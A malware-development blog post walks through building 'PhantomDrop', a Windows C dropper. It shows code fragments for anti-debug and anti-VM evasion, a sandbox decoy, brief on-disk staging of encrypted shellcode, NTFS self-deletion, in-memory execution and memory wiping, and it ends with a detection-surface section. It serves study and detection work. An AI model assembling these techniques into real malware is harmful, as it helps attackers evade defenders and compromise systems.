---
title: "PhantomDrop: an ephemeral dropper that cleans up after itself"
date: 2026-12-26
draft: false
description: "Building an ephemeral dropper in C that minimizes payload time on disk, self-deletes via NTFS ADS, and leaves nothing behind in memory."
summary: "Walkthrough of PhantomDrop, a dropper I built to study ephemeral file operations, self-deletion via NTFS alternate data streams, and in-memory payload execution with full cleanup."
tags: ["malware-dev", "windows", "evasion", "dropper", "ntfs", "anti-debug", "anti-vm"]
categories: ["Malware Development"]
series: []
---

{{< alert icon="triangle-exclamation" >}}
Educational content. Everything referenced here was studied and tested in an isolated lab, to
understand how this software works. None of it is meant to be used against systems you are not
authorized to test.
{{< /alert >}}

After going through Maldev Academy, I wanted to build something that ties together several of the concepts I had studied: file operations, encryption, anti-analysis, self-deletion, in-memory execution. Not as separate exercises this time, but as a single pipeline where each stage feeds the next. That project became **PhantomDrop**.

The idea is simple: a dropper whose payload spends the absolute minimum time on disk. The encrypted shellcode is written to a temp file, read back into memory, the file is deleted, the dropper binary itself is deleted, and execution happens entirely in memory. When the process exits, nothing remains on disk, and nothing remains in RAM either.

## The pipeline

PhantomDrop runs seven stages in sequence. If any check fails early, execution stops or takes a different path.

```
TLS Callback → Anti-Debug → Anti-VM → Drop → Read+Delete → Self-Delete → Decrypt+Execute → Cleanup
```

Each stage has a clear job, and I will go through them one by one.

## Stage 0: TLS Callback

Before `main()` even runs, a TLS callback inspects the first byte of the `main` function. If it finds `0xCC` (the `int 3` opcode that debuggers plant as a software breakpoint), it knows someone has set a breakpoint on the entry point.

The response is not just to exit. The callback overwrites the first 0x500 bytes of `main` with `0xFF`, corrupting the function entirely, then calls `ExitProcess`. If a debugger somehow intercepts the exit, the corrupted entry point will crash before anything useful runs.

```c
VOID NTAPI TlsAntiDebug(PVOID DllHandle, DWORD dwReason, PVOID Reserved) {
    if (dwReason != DLL_PROCESS_ATTACH) return;

    if (*(BYTE*)main == 0xCC) {
        DWORD dwOld = 0;
        if (VirtualProtect((LPVOID)main, 0x500, PAGE_EXECUTE_READWRITE, &dwOld)) {
            memset((LPVOID)main, 0xFF, 0x500);
            VirtualProtect((LPVOID)main, 0x500, dwOld, &dwOld);
        }
        ExitProcess(0xDEAD);
    }
}
```

This runs because the callback is registered in the PE's `.CRT$XLB` section, which Windows processes during image loading, well before the CRT initialization calls `main`.

## Stage 1: Anti-Debugging

Six checks run in parallel, each with a weight. If the total score is above zero, the dropper exits.

| Check | What it does | Weight |
|-------|-------------|--------|
| PEB BeingDebugged | Reads the PEB directly via the GS/FS segment register | 3 |
| NtGlobalFlag | Checks if the PEB's NtGlobalFlag equals 0x70 (heap debug flags) | 2 |
| NtQueryInformationProcess | Queries ProcessDebugPort and ProcessDebugObjectHandle | 3 |
| Hardware Breakpoints | Reads DR0-DR3 via GetThreadContext | 2 |
| Process Blacklist | Snapshots running processes, compares against known debuggers and analysis tools | 3 |
| DebugBreak Exception | Calls DebugBreak() inside a SEH block. Without a debugger, the exception handler catches it. With a debugger, the debugger intercepts it. | 2 |

The weighted scoring is a design choice. A single check can be bypassed individually, but combining them with weights makes selective patching harder. The blacklist covers the usual suspects: x64dbg, IDA, WinDbg, Process Hacker, Procmon, Wireshark, Fiddler, dnSpy.

## Stage 2: Anti-VM Gate

Six checks determine whether the dropper is running in a sandbox. The difference with anti-debug: here the response is not to exit silently. PhantomDrop drops a **decoy file** instead.

| Check | Threshold |
|-------|-----------|
| CPU count | < 2 |
| RAM | < 2 GB |
| USB history (USBSTOR registry key) | < 2 entries |
| Screen resolution | Not in common list (1920x1080, 2560x1440, etc.) |
| Running processes | < 50 |
| Executable filename | More than 3 digits (sandboxes often rename samples to hashes) |

If the cumulative score reaches 3 or more, the dropper writes a harmless text file that looks like a Windows Update log to `%TEMP%`, then exits cleanly.

```c
static const char g_DecoyContent[] =
    "Windows Update Check\r\n"
    "--------------------\r\n"
    "Status: OK\r\n"
    "Last checked: 2026-12-19 10:30:00 UTC\r\n"
    "No updates available.\r\n";
```

The purpose is to give an automated sandbox something to report without revealing the real payload behavior. An analyst looking at the sandbox report sees a benign file drop and a clean exit.

## Stage 3: Drop Encrypted Payload

The RC4-encrypted shellcode is written to a temp file in `%TEMP%` with a `pd` prefix. A timer starts. This is the moment the payload touches the disk, and the goal from here is to minimize how long that lasts.

```c
DWORD64 tDrop0 = GetTickCount64();

if (!DropPayloadToDisk(g_EncPayload, g_PayloadSize, szDropPath, MAX_PATH * 2)) {
    FAIL("Failed to drop payload.");
    ExitProcess(1);
}
```

## Stage 4: Read Into Memory + Delete File

The temp file is read into a heap buffer, then deleted immediately. The timer stops. In practice, the payload sits on disk for a few milliseconds at most.

```c
if (!ReadAndDeleteFile(szDropPath, &pFileBuffer, &sFileSize)) {
    FAIL("Failed to read and delete payload file.");
    ExitProcess(1);
}

DWORD64 tDrop1 = GetTickCount64();
INFO("Time on disk: %llu ms", (tDrop1 - tDrop0));
```

If `DeleteFileW` fails (the file might be locked by an EDR scanning it), there is a fallback: `DeleteFileViaNtfs`. This function renames the file's default data stream to a random ADS name via `SetFileInformationByHandle` with `FileRenameInfo`, then marks it for deletion. The technique works because NTFS allows renaming streams on an open file, and once the data stream is renamed away, the file entry becomes empty and can be deleted even if something else holds a handle to the original stream.

## Stage 5: Self-Delete the Dropper

This is the technique documented by [@jonaslyk](https://twitter.com/jonaslyk). The dropper deletes its own binary while it is still running.

The approach works in two steps:

1. Open the dropper's own file with `DELETE` access and rename its `$DATA` stream to a random name via `SetFileInformationByHandle(FileRenameInfo)`.
2. Close and reopen the file, then mark it for deletion using `FileDispositionInfoEx` with `FILE_DISPOSITION_FLAG_DELETE | FILE_DISPOSITION_FLAG_POSIX_SEMANTICS`.

The POSIX semantics flag (available on Windows 10 1903+) is key: it removes the directory entry immediately while the file data persists until all handles close. For older Windows 10 builds, there is a fallback to the classic `FileDispositionInfo`.

```c
FILE_DISPOSITION_INFO_EX2 infoEx = {
    .Flags = FILE_DISPOSITION_FLAG_DELETE | FILE_DISPOSITION_FLAG_POSIX_SEMANTICS
};
bResult = SetFileInformationByHandle(hFile,
    (FILE_INFO_BY_HANDLE_CLASS)FileDispositionInfoEx_,
    &infoEx, sizeof(infoEx));

if (!bResult) {
    FILE_DISPOSITION_INFO classic = { .DeleteFile = TRUE };
    bResult = SetFileInformationByHandle(hFile,
        FileDispositionInfo, &classic, sizeof(classic));
}
```

When the process exits, the file is gone. No dropper on disk, no trace of the binary.

## Stage 6: Decrypt + Execute

The encrypted payload is in a heap buffer. It needs to become executable code.

1. `VirtualAlloc` with `PAGE_READWRITE` to get a fresh region.
2. Copy the encrypted payload there.
3. RC4 decrypt in place.
4. Wipe the RC4 state with `SecureZeroMemory`.
5. `VirtualProtect` to change the page to `PAGE_EXECUTE_READ`.
6. `CreateThread` on the decrypted buffer.
7. `WaitForSingleObject` to let the payload run.

The encryption is RC4, chosen over XOR because a stream cipher does not produce repeating patterns. A XOR with a short key leaves obvious frequency patterns in the ciphertext. RC4 generates a pseudorandom keystream from the KSA + PRGA stages, so the encrypted payload looks like random bytes regardless of key length.

The RW to RX transition is deliberate. Allocating directly as RWX is a well-known detection signal. Separating the write phase (RW) from the execute phase (RX) is cleaner, and no page is ever writable and executable at the same time.

## Stage 7: Cleanup

After the payload thread finishes, everything is wiped:

- The executable region is flipped back to `PAGE_READWRITE`, zeroed with `SecureZeroMemory`, then freed with `VirtualFree`.
- The heap buffer (the encrypted payload) is zeroed and freed.

```c
if (pFileBuffer) {
    SecureZeroMemory(pFileBuffer, sFileSize);
    HeapFree(GetProcessHeap(), 0, pFileBuffer);
}
```

`SecureZeroMemory` is used instead of plain `memset` because the compiler cannot optimize it away. A regular `memset` on a buffer that is freed right after can be removed by the optimizer, since the write has no observable effect. `SecureZeroMemory` is a volatile write that is guaranteed to stay.

At this point: no file on disk (payload deleted, dropper deleted), no cleartext shellcode in memory, no RC4 key material in memory.

## Why the payload touches disk at all

A fair question: if the goal is to minimize disk footprint, why not embed the shellcode in the binary and skip the file drop entirely?

There are two reasons. First, this is a dropper study. Droppers by definition write something to disk and then execute it. The interesting part is not avoiding disk contact, it is seeing how short you can make that window and what it takes to reliably clean up.

Second, the approach decouples the payload from the dropper. The encrypted blob could come from a network socket, a named pipe, or a C2 channel instead of an embedded array. The drop-read-delete cycle stays the same regardless of where the payload came from.

## Detection surface

Building something like this is only half the exercise. The other half is understanding where it gets caught.

- **Sysmon Event ID 11 + 23/26**: file creation in `%TEMP%` followed by immediate deletion. That pattern is unusual enough to trigger rules on its own.
- **SetFileInformationByHandle with FileRenameInfo on the process image**: this is the self-deletion tell. Any process renaming its own data stream is suspicious.
- **RW to RX transition on VirtualAlloc memory**: the classic injection signal. EDRs watch for this via kernel callbacks.
- **NtQueryInformationProcess with debug class flags**: the anti-debug calls themselves are observable and can be used as an indicator.
- **Cluster of GetSystemInfo + GlobalMemoryStatusEx + USBSTOR reads**: the anti-VM fingerprinting pattern. A YARA rule or behavioral signature can flag this combination.
- **TLS directory presence**: a small binary with TLS callbacks that does not visibly use thread-local storage. Static analysis can flag this.

## Building

MSVC (from a x64 Native Tools Command Prompt):

```bat
compile_msvc.bat
```

Or MinGW cross-compilation from Linux:

```bash
sudo apt install gcc-mingw-w64-x86-64
make
```

Payload preparation with the included Python helper:

```bash
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o payload.bin
python3 encrypt_payload.py payload.bin
# paste the output arrays into src/main.c, rebuild
```

## What I took away from this

The main lesson is that the primitives are all public API. `VirtualAlloc`, `SetFileInformationByHandle`, `CreateThread`, `GetTickCount64`. There is nothing hidden here. What makes a dropper effective is how it sequences those calls and how much cleanup it does. And what makes it detectable is the same thing: the sequence and timing of those calls create a behavioral fingerprint that a well-tuned EDR will catch.

Building PhantomDrop reinforced something I keep coming back to: the best way to understand an attacker technique is to implement it yourself, end to end, and then write the detection for it.

## References

- [@jonaslyk](https://twitter.com/jonaslyk) for the self-deletion technique
- [SetFileInformationByHandle (Microsoft)](https://learn.microsoft.com/en-us/windows/win32/api/fileapi/nf-fileapi-setfileinformationbyhandle)
- [NtQueryInformationProcess (Microsoft)](https://learn.microsoft.com/en-us/windows/win32/api/winternl/nf-winternl-ntqueryinformationprocess)
- [Maldev Academy](https://maldevacademy.com/)
